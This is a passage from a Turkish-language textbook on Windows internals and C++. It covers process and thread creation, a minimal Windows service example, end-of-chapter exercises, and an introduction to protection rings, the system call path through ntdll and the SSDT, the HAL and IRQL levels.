        std::cout << "  hProcess: 0x" << std::hex 
                  << reinterpret_cast<uintptr_t>(pi.hProcess) << std::dec << std::endl;
        
        // Bekle (5 saniye timeout)
        std::cout << "  Bekleniyor..." << std::endl;
        DWORD waitResult = WaitForSingleObject(pi.hProcess, 5000);
        
        if (waitResult == WAIT_OBJECT_0) {
            DWORD exitCode;
            GetExitCodeProcess(pi.hProcess, &exitCode);
            std::cout << "  Process bitti, exit code: " << exitCode << std::endl;
        } else {
            std::cout << "  Timeout — process hala calisiyor" << std::endl;
            TerminateProcess(pi.hProcess, 1);
        }
        
        CloseHandle(pi.hProcess);
        CloseHandle(pi.hThread);
    }
    
    // ── 2. Mevcut process bilgisi ──
    std::cout << "\n-- Mevcut Process Bilgisi --" << std::endl;
    std::cout << "  PID            : " << GetCurrentProcessId() << std::endl;
    std::cout << "  TID            : " << GetCurrentThreadId() << std::endl;
    std::cout << "  Session ID     : ";
    DWORD sessionId;
    ProcessIdToSessionId(GetCurrentProcessId(), &sessionId);
    std::cout << sessionId << std::endl;
    
    // ── 3. Thread oluştur ──
    std::cout << "\n-- CreateThread --" << std::endl;
    
    auto threadFunc = [](LPVOID param) -> DWORD {
        int id = *static_cast<int*>(param);
        std::cout << "  Thread " << id << " calisiyor (TID: " 
                  << GetCurrentThreadId() << ")" << std::endl;
        Sleep(100);
        return 42;
    };
    
    int threadParam = 1;
    HANDLE hThread = CreateThread(
        nullptr,        // Güvenlik
        0,              // Stack boyutu (0 = varsayılan 1MB)  
        threadFunc,     // Thread fonksiyonu
        &threadParam,   // Parametre
        0,              // Flags (0 = hemen başla)
        nullptr         // Thread ID çıkışı
    );
    
    if (hThread) {
        WaitForSingleObject(hThread, INFINITE);
        DWORD exitCode;
        GetExitCodeThread(hThread, &exitCode);
        std::cout << "  Thread bitti, return: " << exitCode << std::endl;
        CloseHandle(hThread);
    }
    
    return 0;
}
```

---

## 8.6 — Windows Service Geliştirme

### 🔬 Teknik Derinlik

```cpp
// mini_service.cpp
// Derleme: cl /EHsc /W4 /std:c++17 mini_service.cpp Advapi32.lib
// Kurulum: sc create MyTestSvc binPath= "C:\...\mini_service.exe"
// Başlat:  sc start MyTestSvc
// Durdur:  sc stop MyTestSvc
// Sil:     sc delete MyTestSvc

#include <Windows.h>
#include <iostream>
#include <fstream>
#include <chrono>
#include <string>

#pragma comment(lib, "Advapi32.lib")

#define SERVICE_NAME "MyTestService"

SERVICE_STATUS        g_status = {};
SERVICE_STATUS_HANDLE g_statusHandle = nullptr;
HANDLE                g_stopEvent = nullptr;

void WriteLog(const char* msg) {
    std::ofstream log("C:\\temp\\service_log.txt", std::ios::app);
    auto now = std::chrono::system_clock::now();
    auto t = std::chrono::system_clock::to_time_t(now);
    log << std::ctime(&t) << "  " << msg << std::endl;
}

void ReportStatus(DWORD state, DWORD exitCode = 0, DWORD waitHint = 0) {
    static DWORD checkpoint = 1;
    g_status.dwCurrentState = state;
    g_status.dwWin32ExitCode = exitCode;
    g_status.dwWaitHint = waitHint;
    g_status.dwCheckPoint = (state == SERVICE_RUNNING || state == SERVICE_STOPPED) 
                            ? 0 : checkpoint++;
    SetServiceStatus(g_statusHandle, &g_status);
}

// Service kontrol handler (stop, pause, vb.)
DWORD WINAPI ServiceCtrlHandler(DWORD control, DWORD eventType, 
                                 LPVOID eventData, LPVOID context) {
    switch (control) {
        case SERVICE_CONTROL_STOP:
            WriteLog("STOP komutu alindi");
            ReportStatus(SERVICE_STOP_PENDING, 0, 3000);
            SetEvent(g_stopEvent);
            return NO_ERROR;
            
        case SERVICE_CONTROL_INTERROGATE:
            return NO_ERROR;
            
        default:
            return ERROR_CALL_NOT_IMPLEMENTED;
    }
}

// Servisin ana iş döngüsü
void WINAPI ServiceMain(DWORD argc, LPSTR* argv) {
    g_statusHandle = RegisterServiceCtrlHandlerExA(SERVICE_NAME, ServiceCtrlHandler, nullptr);
    if (!g_statusHandle) return;
    
    g_status.dwServiceType = SERVICE_WIN32_OWN_PROCESS;
    g_status.dwControlsAccepted = SERVICE_ACCEPT_STOP;
    
    ReportStatus(SERVICE_START_PENDING, 0, 3000);
    
    g_stopEvent = CreateEvent(nullptr, TRUE, FALSE, nullptr);
    if (!g_stopEvent) { ReportStatus(SERVICE_STOPPED, GetLastError()); return; }
    
    WriteLog("Servis BASLATILDI");
    ReportStatus(SERVICE_RUNNING);
    
    // ── Ana döngü: stop sinyali gelene kadar çalış ──
    while (WaitForSingleObject(g_stopEvent, 5000) == WAIT_TIMEOUT) {
        WriteLog("Servis calisiyor... (heartbeat)");
        // Gerçek iş burada yapılır: log toplama, monitoring, vb.
    }
    
    WriteLog("Servis DURDURULUYOR");
    CloseHandle(g_stopEvent);
    ReportStatus(SERVICE_STOPPED);
}

int main() {
    // Servis olarak mı yoksa konsoldan mı çalışıyor?
    SERVICE_TABLE_ENTRYA serviceTable[] = {
        { const_cast<char*>(SERVICE_NAME), ServiceMain },
        { nullptr, nullptr }
    };
    
    if (!StartServiceCtrlDispatcherA(serviceTable)) {
        if (GetLastError() == ERROR_FAILED_SERVICE_CONTROLLER_CONNECT) {
            // Konsoldan çalışıyor → yardım mesajı göster
            std::cout << "=== Windows Service Demo ===" << std::endl;
            std::cout << "  Bu bir Windows servisidir." << std::endl;
            std::cout << "  Kurulum:  sc create " << SERVICE_NAME 
                      << " binPath= \"<tam_yol>\"" << std::endl;
            std::cout << "  Baslat:   sc start " << SERVICE_NAME << std::endl;
            std::cout << "  Durdur:   sc stop " << SERVICE_NAME << std::endl;
            std::cout << "  Log:      C:\\temp\\service_log.txt" << std::endl;
            std::cout << "  Sil:      sc delete " << SERVICE_NAME << std::endl;
        }
    }
    
    return 0;
}
```

---

## 8.7 — Bölüm Özet Tablosu

| Kavram | API | Kritik Not |
|--------|-----|-----------|
| Handle | CreateFile, CloseHandle | RAII ile yönet, leak'e dikkat |
| Unicode | W fonksiyonlar, MultiByteToWideChar | Her zaman W versiyonu kullan |
| Dosya | CreateFile, ReadFile, MapViewOfFile | Memory-mapped = büyük dosyalar için |
| Registry | RegOpenKeyEx, RegQueryValueEx | HKLM = sistem, HKCU = kullanıcı |
| Process | CreateProcess, WaitForSingleObject | lpCommandLine değiştirilebilir olmalı |
| Thread | CreateThread | Tercih: std::thread veya thread pool |
| Service | RegisterServiceCtrlHandler | sc.exe ile yönetilir |

---

## 📝 Bölüm Sonu Ödevi

### Ödev 1: "System Info Collector" (Temel)
Registry ve Windows API kullanarak sistem bilgisi toplayan bir araç yaz: OS versiyonu, CPU, RAM, disk alanı, ağ adaptörleri, yüklü programlar. Sonucu JSON formatında dosyaya kaydet.

### Ödev 2: "File Monitor Service" (Orta)
Belirtilen bir dizini izleyen Windows servisi yaz (ReadDirectoryChangesW). Dosya oluşturulduğunda, değiştirildiğinde veya silindiğinde log tut. Servisi sc.exe ile kur ve test et.

### Ödev 3: "Handle Leak Hunter" (İleri)
NtQuerySystemInformation ile çalışan tüm process'lerin handle tablolarını oku. Her process'in kaç açık handle'ı olduğunu göster. Belirli bir eşiğin üstündeki process'leri "muhtemel handle leak" olarak işaretle.

---

## 🏆 PART II CHECKPOINT PROJESİ: "System Reconnaissance Tool"

> Bu proje, Part II'de öğrendiğiniz tüm bilgileri birleştirir: debugging (Böl.6), exception handling (Böl.7), Windows API (Böl.8).

### Proje Gereksinimleri

Tek bir EXE'de kapsamlı sistem bilgisi toplayan ve raporlayan araç:

```
Kullanım: sysrecon.exe [--json output.json]

Toplanan Bilgiler:
1. Sistem (Registry + API):
   - OS adı, build numarası, mimari
   - Bilgisayar adı, kullanıcı adı
   - Uptime, boot zamanı

2. Donanım (API):
   - CPU: CPUID string, çekirdek/thread sayısı
   - RAM: toplam, kullanılan, free (GlobalMemoryStatusEx)
   - Disk: her partition için boyut/free alan

3. Güvenlik Durumu:
   - DEP etkin mi? (GetSystemDEPPolicy)
   - UAC seviyesi (Registry)
   - Windows Defender durumu

4. Ağ (Winsock):
   - Hostname, IP adresleri
   - Aktif TCP bağlantıları (GetTcpTable)

5. Çalışan Servisler (Registry + API):
   - Toplam servis sayısı, çalışan/durmuş ayrımı

6. Exception Handling Demo:
   - SEH ile donanım bilgisi okuma hatalarını yakala
   - Hatalı bilgi okunamazsa "(erişilemedi)" göster, crash etme

Çıktı:
  - Konsola renkli ve formatlanmış rapor
  - --json ile JSON dosyasına kaydet

Kullanılan Kavramlar:
  - Bölüm 6: Hata ayıklama, sembol kullanımı
  - Bölüm 7: SEH/VEH ile hata yönetimi (crash-resistant)
  - Bölüm 8: Handle, Registry, Unicode, CreateProcess, Service
```

Bu projeyi tamamladıysanız, Part III'e (Windows Internals) geçmeye hazırsınız.

---

*Sonraki Bölüm: **Bölüm 9 — Windows Mimari Modeli: Ring 0/3, System Call, HAL ve NTOSKRNL***



# ═══════════════════════════════════════════════════════════════════════════════
# KISIM II — WINDOWS İÇYAPISI & KERNEL PROGRAMLAMA
# ═══════════════════════════════════════════════════════════════════════════════

---

# BÖLÜM 9: Windows Mimari Modeli — Ring 0/3, System Call Akışı, HAL ve NTOSKRNL

**"Windows Internals, Cybersecurity ve Modern C++ ile Ustalık"**
**Yazar:** Berkehan Arda ÖZDEMİR (2250356014)

---

> *"İşletim sistemi bir orkestra şefidir. Donanımı çalmaz — ama onsuz hiçbir enstrüman uyumlu ses çıkaramaz."*

---

## 9.0 — Bu Bölümde Ne Öğreneceksin?

Bu bölüm, Windows işletim sisteminin **temel mimari modelini** sıfırdan inşa eder. Kitabın bundan sonraki tüm bölümleri — PE formatı, process/thread yapıları, kernel driver geliştirme, AV/EDR mimarisi — bu bölümdeki kavramlar üzerine oturur. Burayı sağlam anlamadan ileriye geçmek, temelsiz bina inşa etmek gibidir.

Bu bölümün sonunda şunları bileceksin:

- **Ring 0** ve **Ring 3** nedir, neden var, aralarında geçiş nasıl olur
- Bir `ReadFile()` çağrısı kullanıcı modundan çekirdeğe nasıl ulaşır (system call akışı)
- **HAL** (Hardware Abstraction Layer) neden Windows'un en kritik bileşenlerinden biridir
- **NTOSKRNL.exe** nedir, ne iş yapar, içinde neler barındırır
- **SSDT** (System Service Descriptor Table) nasıl çalışır
- Windows'un boot sürecinden masaüstüne kadar olan yolculuğu

---

## 9.1 — İşlemci Koruma Halkaları: Ring 0, Ring 3 ve Neden Varlar

### 🏘️ Köylü Mantığı

Bir devlet binası düşünün. Binada iki bölüm var:

- **Halka açık alan (lobi):** Herkes girebilir, dilekçe verebilir, bilgi alabilir. Ama kasaya, arşive, özel odalara giremez.
- **Yetkili alan (arka odalar):** Sadece devlet memurları girebilir. Kasayı açabilir, belgelere erişebilir, kararları uygulayabilir.

Eğer herkes arka odalara girebilseydi ne olurdu? Birisi kasayı boşaltır, birisi belgeleri yok eder, kaos çıkardı.

İşte **Ring 0** ve **Ring 3** tam bu mantıkla çalışır:

- **Ring 3 (User Mode)** = Halka açık lobi. Senin yazdığın programlar (Chrome, Notepad, oyunlar) burada çalışır. Donanıma doğrudan erişemezler.
- **Ring 0 (Kernel Mode)** = Yetkili arka odalar. İşletim sistemi çekirdeği burada çalışır. Her şeye erişebilir: bellek, disk, ağ kartı, CPU'nun tüm talimatları.

Bir program diskten dosya okumak istediğinde, lobiden bir dilekçe verir (system call), yetkili memur (kernel) bu isteği alır, dosyayı okur ve sonucu geri verir.

### 🔬 Teknik Derinlik

#### 9.1.1 — x86 Koruma Halkaları (Protection Rings)

Intel x86 mimarisi, **dört** koruma halkası tanımlar (Ring 0'dan Ring 3'e). Ancak pratikte büyük işletim sistemleri (Windows, Linux, macOS) sadece **ikisini** kullanır:

```
┌─────────────────────────────────────────────┐
│                  Ring 3                      │
│          (User Mode / Kullanıcı Modu)        │
│                                             │
│   Chrome.exe  Notepad.exe  Game.exe         │
│   calc.exe    cmd.exe      explorer.exe     │
│                                             │
│  ┌─────────────────────────────────────────┐│
│  │              Ring 0                     ││
│  │      (Kernel Mode / Çekirdek Modu)      ││
│  │                                         ││
│  │  ntoskrnl.exe   hal.dll   win32k.sys    ││
│  │  ntfs.sys       tcpip.sys  ndis.sys     ││
│  │  Sürücüler (Drivers)                    ││
│  └─────────────────────────────────────────┘│
└─────────────────────────────────────────────┘
```

**Neden Ring 1 ve Ring 2 kullanılmıyor?**

Tarihsel olarak Ring 1 ve Ring 2, aygıt sürücüleri gibi "yarı ayrıcalıklı" kod için tasarlanmıştı. Ancak pratikte:

1. **Karmaşıklık:** Dört seviyeli koruma, işletim sistemi tasarımını ciddi şekilde karmaşıklaştırır.
2. **Performans:** Her halka geçişinde CPU ek maliyet (overhead) yaratır.
3. **Taşınabilirlik:** ARM, RISC-V gibi diğer mimariler sadece iki seviyeyi (EL0/EL1 veya U/S) destekler. Portatif bir OS tasarlamak için iki seviye yeterlidir.

> **Not:** Modern sanallaştırma (VT-x) ile birlikte **Ring -1** kavramı ortaya çıkmıştır. Hypervisor (VMM) bu seviyede çalışır ve Ring 0'daki OS çekirdeğini bile kontrol edebilir. Buna **VMX Root Mode** denir. Intel bunu 2005'te VT-x teknolojisiyle tanıttı.

#### 9.1.2 — CPL, DPL ve RPL: Ayrıcalık Kontrol Mekanizması

CPU, o an hangi halkada çalıştığını **CS (Code Segment) register'ının** alt 2 bitinden okur. Bu değere **CPL (Current Privilege Level)** denir:

| CPL Değeri | Halka | Anlam |
|-----------|-------|-------|
| `0b00` (0) | Ring 0 | Kernel Mode — tam yetki |
| `0b01` (1) | Ring 1 | Kullanılmıyor |
| `0b10` (2) | Ring 2 | Kullanılmıyor |
| `0b11` (3) | Ring 3 | User Mode — kısıtlı yetki |

```nasm
; CS register'ının son 2 bitini okumak (kavramsal):
; CS = 0x0033 → ikili: 0000 0000 0011 0011
;                                       ^^
;                                       CPL = 3 (Ring 3, User Mode)
;
; CS = 0x0010 → ikili: 0000 0000 0001 0000
;                                       ^^
;                                       CPL = 0 (Ring 0, Kernel Mode)
```

Ek olarak:
- **DPL (Descriptor Privilege Level):** Bir segment veya gate'e erişim için gereken minimum ayrıcalık seviyesi. GDT/LDT girişlerinde tanımlanır.
- **RPL (Requested Privilege Level):** Segment selector'da belirtilen, istek sahibinin talep ettiği ayrıcalık seviyesi.

Erişim kuralı basittir: **`max(CPL, RPL) <= DPL`** olmalıdır. Aksi halde CPU bir **#GP (General Protection Fault)** exception'ı fırlatır.

#### 9.1.3 — Ring 3'ten Yapılamayan Şeyler

User Mode'daki bir program şunları **yapamaz**:

| Yasak İşlem | Neden | Sonuç |
|-------------|-------|-------|
| `IN` / `OUT` talimatları (port I/O) | Donanıma doğrudan erişim | #GP Exception |
| `MOV CR0, RAX` (kontrol register yazma) | CPU modunu değiştirme girişimi | #GP Exception |
| `LGDT`, `LIDT`, `LLDT` talimatları | Sistem tablolarını değiştirme | #GP Exception |
| `HLT` talimatı | CPU'yu durdurma | #GP Exception |
| `WRMSR` / `RDMSR` (bir kısmı) | Model-specific register erişimi | #GP Exception |
| Başka process'in belleğine erişim | Sayfa tablosu izni yok | #PF (Page Fault) |
| Çekirdek belleğine erişim | Supervisor bit set | #PF (Page Fault) |

Bu kısıtlamalar **donanım düzeyinde** uygulanır — yazılımla atlatılamaz (kernel exploit olmadan).

### 🏭 Atölye: Hangi Modda Çalıştığını Kontrol Etme

Windows'ta bir process'in kernel mode'da çalışıp çalışmadığını doğrudan kontrol edemezsiniz (çünkü user mode'dasınız), ama **dolaylı olarak** bunu anlayabilirsiniz:

```cpp
// is_elevated.cpp — Process'in yönetici olarak çalışıp çalışmadığını kontrol et
// Bu Ring 0/3 değil, ama yetki seviyesini anlamak için iyi bir başlangıç.
// Derleme: cl /EHsc /W4 is_elevated.cpp

#include <Windows.h>
#include <iostream>

// Fonksiyon: Mevcut process'in elevated (yönetici) olarak çalışıp 
// çalışmadığını kontrol eder.
//
// Parametreler: Yok
// Dönüş: true → yönetici, false → normal kullanıcı
//
// İç mantık:
//   1. OpenProcessToken() ile mevcut process'in access token'ını alır
//   2. GetTokenInformation() ile token'ın elevation durumunu sorgular
//   3. TOKEN_ELEVATION yapısındaki TokenIsElevated alanını okur
bool IsProcessElevated() {
    HANDLE hToken = nullptr;
    
    // OpenProcessToken: Mevcut process'in güvenlik token'ını açar.
    // GetCurrentProcess() → mevcut process'in pseudo-handle'ı (her zaman -1)
    // TOKEN_QUERY → token bilgisini okuma izni istiyoruz
    // &hToken → açılan token handle'ı buraya yazılır
    if (!OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &hToken)) {
        std::cerr << "OpenProcessToken basarisiz. Hata: " 
                  << GetLastError() << std::endl;
        return false;
    }

    TOKEN_ELEVATION elevation{};
    DWORD dwSize = sizeof(TOKEN_ELEVATION);
    
    // GetTokenInformation: Token'dan belirli bir bilgiyi sorgular.
    // hToken → hangi token'dan bilgi alınacak
    // TokenElevation → ne tür bilgi istediğimiz (elevation durumu)
    // &elevation → sonucun yazılacağı buffer
    // sizeof(elevation) → buffer boyutu
    // &dwSize → gerçekte yazılan byte sayısı
    if (!GetTokenInformation(hToken, TokenElevation, 
                              &elevation, sizeof(elevation), &dwSize)) {
        std::cerr << "GetTokenInformation basarisiz. Hata: " 
                  << GetLastError() << std::endl;
        CloseHandle(hToken);
        return false;
    }

    CloseHandle(hToken);
    
    // TokenIsElevated: 0 ise normal kullanıcı, 0 değilse yönetici
    return elevation.TokenIsElevated != 0;
}

int main() {
    std::cout << "=== Ring 3 Yetki Kontrolu ===" << std::endl;
    std::cout << "Process ID    : " << GetCurrentProcessId() << std::endl;
    std::cout << "Yonetici mi?  : " << (IsProcessElevated() ? "EVET" : "HAYIR") 
              << std::endl;
    std::cout << "Not: Tum programlar Ring 3'te calisir. " 
              << "Yonetici olmak Ring 0 degil, sadece daha fazla API erisimi demektir."
              << std::endl;
    return 0;
}
```

> **Kritik Ayrım:** "Yönetici olarak çalıştır" demek Ring 0'a geçmek **değildir**. Hâlâ Ring 3'tesiniz. Sadece daha fazla Windows API'sine ve sistem kaynaklarına erişim izniniz olur. Ring 0'a geçmek için ya **kernel driver** yazmanız ya da bir **system call** tetiklemeniz gerekir.

---

## 9.2 — System Call (Sistem Çağrısı): Ring 3'ten Ring 0'a Geçiş

### 🏘️ Köylü Mantığı

Bir banka düşünün. Siz müşteri olarak lobidesiniz (Ring 3). Kasadaki paranızı çekmek istiyorsunuz. Ama kasaya kendiniz gidemezsiniz. Ne yaparsınız?

1. Bir **form** doldurursunuz (parametreleri hazırlama)
2. Formu **gişe bankoya** verirsiniz (system call talimatı: `SYSCALL`)
3. Banko memuru formu alır, arkaya gider, kasayı açar, parayı çeker (kernel fonksiyonu çalışır)
4. Paranızı size geri verir (sonucu döndürür)
5. Siz tekrar lobiye dönersiniz (Ring 3'e geri dönüş)

Hiçbir zaman kasaya (Ring 0) kendiniz girmediniz. Ama işiniz yapıldı.

### 🔬 Teknik Derinlik

#### 9.2.1 — System Call Akışının Tam Anatomisi

Bir `ReadFile()` çağrısının Ring 3'ten Ring 0'a ve geri dönüş yolculuğu:

```
Kullanıcı Programı (Ring 3)
│
│  ReadFile(hFile, buffer, nBytes, &bytesRead, NULL);
│
▼
KERNEL32.DLL (Ring 3) ─────── Windows API katmanı
│
│  ReadFile() → dahili olarak NtReadFile() çağırır
│
▼
NTDLL.DLL (Ring 3) ─────── Son kullanıcı modu katmanı
│
│  NtReadFile():
│    mov r10, rcx          ; 1. parametre r10'a (Windows calling convention)
│    mov eax, 0x0006       ; eax'a syscall numarası yüklenir
│    syscall               ; ★ CPU BURADA RING 0'A GEÇİŞ YAPAR ★
│
▼
══════════════ KULLANICI / ÇEKİRDEK SINIRI ══════════════
▼
NTOSKRNL.EXE (Ring 0) ─────── Windows çekirdeği
│
│  KiSystemCall64():
│    1. Kullanıcının stack'ini kernel stack'e kaydeder
│    2. eax'taki syscall numarasını SSDT tablosunda arar
│    3. SSDT[0x0006] → NtReadFile() kernel fonksiyonunu bulur
│    4. Parametreleri doğrular (ProbeForWrite vs.)
│    5. NtReadFile() kernel implementasyonunu çağırır
│
│  NtReadFile() (Kernel):
│    → IoManager'a I/O request packet (IRP) gönderir
│    → Dosya sistemi sürücüsü (ntfs.sys) IRP'yi işler
│    → Disk sürücüsünden veri okunur
│    → Okunan veri kullanıcının buffer'ına kopyalanır
│
│  sysret               ; ★ CPU RING 3'E GERİ DÖNER ★
│
▼
══════════════ ÇEKİRDEK / KULLANICI SINIRI ══════════════
▼
Kullanıcı programı devam eder
│
│  bytesRead = okunan byte sayısı
│  Sonuç: buffer'da dosyanın içeriği var
```

#### 9.2.2 — `SYSCALL` Talimatı (x86-64)

`SYSCALL`, AMD64 mimarisinde Ring 3'ten Ring 0'a geçiş için kullanılan özel CPU talimatıdır. Eski `INT 0x2E` (Windows) veya `INT 0x80` (Linux) yöntemlerinin yerine gelmiştir.

`SYSCALL` talimatı şunları yapar (mikro-mimari düzeyde):

```
1. RCX ← RIP (geri dönüş adresi kaydedilir)
2. R11 ← RFLAGS (bayraklar kaydedilir)
3. RIP ← IA32_LSTAR MSR (kernel entry point adresi yüklenir)
4. CS  ← IA32_STAR MSR [47:32] (kernel code segment)
5. SS  ← IA32_STAR MSR [47:32] + 8 (kernel stack segment)
6. CPL ← 0 (Ring 0'a geçiş!)
7. RFLAGS ← RFLAGS & ~IA32_FMASK (belirli bayraklar temizlenir)
```

**Geri dönüş:** `SYSRET` talimatı tam tersini yapar:
```
1. RIP ← RCX (kaydedilmiş geri dönüş adresi)
2. RFLAGS ← R11 (kaydedilmiş bayraklar)
3. CS ← IA32_STAR MSR [63:48] + 16 (user code segment)
4. SS ← IA32_STAR MSR [63:48] + 8 (user stack segment)
5. CPL ← 3 (Ring 3'e geri dönüş!)
```

**IA32_LSTAR MSR nedir?** Windows boot sırasında bu MSR'a `KiSystemCall64` fonksiyonunun adresini yazar. Yani her `SYSCALL` talimatı doğrudan `KiSystemCall64`'e atlar.

```cpp
// Bu MSR'ı okumak kernel driver'dan yapılabilir:
// ULONG64 lstar_value = __readmsr(0xC0000082); // IA32_LSTAR
// lstar_value → KiSystemCall64'ün adresi
```

#### 9.2.3 — NTDLL.DLL: Son Kullanıcı Modu Kapısı

`ntdll.dll`, her Windows process'ine otomatik olarak yüklenen ilk DLL'dir. **Tüm system call'lar** bu DLL üzerinden geçer. Hiçbir user-mode program doğrudan `SYSCALL` çağırmaz — hepsi ntdll'in stub fonksiyonlarını kullanır.

Bir ntdll stub fonksiyonu şöyle görünür (x64dbg ile baktığınızda):

```nasm
; ntdll!NtReadFile — Windows 10 22H2 örneği
; (Syscall numaraları her Windows sürümünde DEĞİŞİR!)

ntdll!NtReadFile:
    mov     r10, rcx            ; rcx'i r10'a kopyala (SYSCALL rcx'i bozacak)
    mov     eax, 6              ; syscall numarası = 0x0006
    test    byte ptr [7FFE0308h], 1  ; SharedUserData.SystemCall kontrolü
    jne     use_int2e           ; Eğer eski yöntem gerekiyorsa INT 2E kullan
    syscall                     ; Modern yöntem: SYSCALL talimatı
    ret                         ; Ring 3'e döndükten sonra çağırana dön

use_int2e:
    int     2Eh                 ; Eski yöntem (compat mode)
    ret
```

> **Güvenlik Notu:** EDR/AV yazılımları genellikle `ntdll.dll`'deki bu stub fonksiyonlarına **hook** atarak tüm system call'ları izler. Bölüm 27'de bunu detaylı inceleyeceğiz. Bölüm 30'daki "Direct Syscall" tekniği ise bu hook'ları atlatmak (veya savunma perspektifinden: bu atlatmayı tespit etmek) üzerinedir.

#### 9.2.4 — Syscall Numaraları ve SSDT

Her NT fonksiyonunun bir **syscall numarası** vardır. Bu numara Windows sürümüne göre **DEĞİŞİR** — bu çok önemli bir detaydır:

| NT Fonksiyonu | Win 7 | Win 10 1809 | Win 10 22H2 | Win 11 |
|--------------|-------|-------------|-------------|--------|
| NtReadFile | 0x0003 | 0x0006 | 0x0006 | 0x0006 |
| NtWriteFile | 0x0005 | 0x0008 | 0x0008 | 0x0008 |
| NtCreateFile | 0x0052 | 0x0055 | 0x0055 | 0x0055 |
| NtOpenProcess | 0x0023 | 0x0026 | 0x0026 | 0x0026 |
| NtAllocateVirtualMemory | 0x0015 | 0x0018 | 0x0018 | 0x0018 |
| NtProtectVirtualMemory | 0x004D | 0x0050 | 0x0050 | 0x0050 |

**SSDT (System Service Descriptor Table):** Kernel'de bulunan bir fonksiyon pointer tablosudur. Syscall numarası bu tablodaki index'tir.

```
SSDT (KeServiceDescriptorTable — ntoskrnl.exe içinde):

Index 0x0000 → NtAccessCheck()        adresi
Index 0x0001 → NtWorkerFactoryReady() adresi
Index 0x0002 → NtAcceptConnectPort()  adresi
...
Index 0x0006 → NtReadFile()           adresi  ← eax=6 ile buraya ulaşılır
...
Index 0x01FF → (son giriş, ~512 fonksiyon)
```

`KiSystemCall64` fonksiyonu şunu yapar:
1. `eax`'taki numarayı alır
2. `KeServiceDescriptorTable.ServiceTable[eax]` adresindeki fonksiyonu bulur
3. O fonksiyonu çağırır

#### 9.2.5 — System Call Performans Maliyeti

Ring geçişi bedava değildir. Maliyet kaynakları:

| Maliyet Kaynağı | Tahmini Cycle |
|-----------------|---------------|
| `SYSCALL` talimatı kendisi | ~50-100 cycle |
| TLB flush (KPTI aktifse) | ~200-500 cycle |
| Kernel stack'e geçiş | ~20-50 cycle |
| SSDT lookup + fonksiyon çağrısı | ~10-20 cycle |
| `SYSRET` ile geri dönüş | ~50-100 cycle |
| **Toplam (KPTI devre dışı)** | **~150-300 cycle** |
| **Toplam (KPTI aktif — Spectre/Meltdown)** | **~500-1000 cycle** |

> **KPTI (Kernel Page Table Isolation):** 2018'deki Meltdown açığı sonrası eklenen bir korumadır. Her Ring geçişinde sayfa tablosu değiştirilir, bu da TLB'yi (Translation Lookaside Buffer) boşaltır ve büyük performans kaybına neden olur. Bölüm 24'te Meltdown/Spectre'ı detaylı inceleyeceğiz.

---

## 9.3 — HAL: Hardware Abstraction Layer (Donanım Soyutlama Katmanı)

### 🏘️ Köylü Mantığı

Düşünün ki farklı markalarda yüzlerce araba var: Toyota, BMW, Mercedes. Hepsinin direksiyonu, freni, gazı var. Siz araba sürmeyi öğrendiğinizde **herhangi bir** arabayı sürebilirsiniz — çünkü arayüz (direksiyon, fren, gaz) standartlaştırılmış.

HAL de aynı mantıkla çalışır. Windows çekirdeği, donanımla doğrudan konuşmaz. Bunun yerine HAL'a "zamanlayıcıyı başlat", "kesmeyi yönet" gibi standart komutlar verir. HAL, bu komutları altındaki spesifik donanıma (Intel, AMD, ARM) uygun şekilde çevirir.

Bu sayede aynı Windows çekirdeği, yüzlerce farklı donanım konfigürasyonunda çalışabilir.

### 🔬 Teknik Derinlik

#### 9.3.1 — HAL Nedir ve Nerede Bulunur?

HAL, `hal.dll` dosyası olarak Windows'un `System32` dizininde bulunur:

```
C:\Windows\System32\hal.dll
```

HAL'ın soyutladığı donanım bileşenleri:

| Bileşen | HAL'ın Sağladığı Soyutlama | Gerçek Donanım |
|---------|---------------------------|----------------|
| **Zamanlayıcı (Timer)** | `HalQueryPerformanceCounter()` | HPET, TSC, APIC Timer |
| **Kesme Kontrolcüsü** | `HalEnableSystemInterrupt()` | Local APIC, I/O APIC |
| **DMA Kontrolcüsü** | `HalAllocateCommonBuffer()` | Chipset DMA engine |
| **CMOS / RTC** | `HalQueryRealTimeClock()` | RTC chip |
| **Bus Erişimi** | `HalGetBusData()` | PCI, PCIe configuration space |
| **Cache Yönetimi** | `HalFlushCommonBuffer()` | CPU cache hierarchy |

#### 9.3.2 — IRQL (Interrupt Request Level)

HAL'ın en kritik kavramlarından biri **IRQL**'dir. Her işlemin bir öncelik seviyesi vardır:

```
IRQL Seviyeleri (x64):

15 — HIGH_LEVEL          ← Sistem durması, NMI
14 — IPI_LEVEL (x86)     ← Inter-Processor Interrupt
13 — CLOCK_LEVEL         ← Saat kesmeleri (context switch tetikleyici)
12 — SYNCH_LEVEL         ← Thread dispatch senkronizasyonu
 4-11 — Device IRQLs     ← Donanım kesmeleri (disk, ağ, USB, vs.)
 3 — (kullanılmıyor)
 2 — DISPATCH_LEVEL      ← Thread scheduler, DPC
 1 — APC_LEVEL           ← Asynchronous Procedure Call
 0 — PASSIVE_LEVEL       ← Normal thread yürütme (user-mode dahil)
```

**Kurallar:**
- Yüksek IRQL'deki kod, düşük IRQL'deki kesmeleri **maskeler** (engeller)
- `DISPATCH_LEVEL` ve üstünde sayfa hatası (page fault) **oluşamaz** → sayfalanmış (paged) belleğe erişemezsiniz → **mavi ekran (BSOD)** riski!
- Kernel driver yazarken IRQL yönetimi en kritik konudur — yanlış IRQL'de yanlış fonksiyon çağırmak sistemi çökertir

```cpp
// Kernel driver'da IRQL kontrolü (kavramsal):
// 
// KeGetCurrentIrql(): Mevcut IRQL seviyesini döndürür
// KeRaiseIrql(): IRQL'yi yükseltir (sadece daha yükseğe çıkılabilir!)
// KeLowerIrql(): IRQL'yi geri düşürür
//
// KIRQL oldIrql;
// KeRaiseIrql(DISPATCH_LEVEL, &oldIrql);  // IRQL 2'ye çık
// // ... kritik bölge, thread preemption devre dışı ...
// KeLowerIrql(oldIrql);                   // eski IRQL'ye dön
```

---

## 9.4 — NTOSKRNL.EXE: Windows Çekirdeğinin Kalbi

### 🏘️ Köylü Mantığı

Bir şehrin belediye binasını düşünün. İçinde farklı departmanlar var:
- **Nüfus müdürlüğü** → Process/thread yönetimi
- **Tapu müdürlüğü** → Bellek yönetimi (hangi bellek kime ait)
- **Güvenlik müdürlüğü** → Erişim kontrolü (kimin neye yetkisi var)
- **Trafik müdürlüğü** → I/O yönetimi (veri akışının düzenlenmesi)
- **Mali müdürlük** → Cache ve performans yönetimi

**NTOSKRNL.EXE** bu belediye binasıdır. Windows'un bütün temel servisleri burada barınır.

### 🔬 Teknik Derinlik

#### 9.4.1 — NTOSKRNL.EXE Nedir?

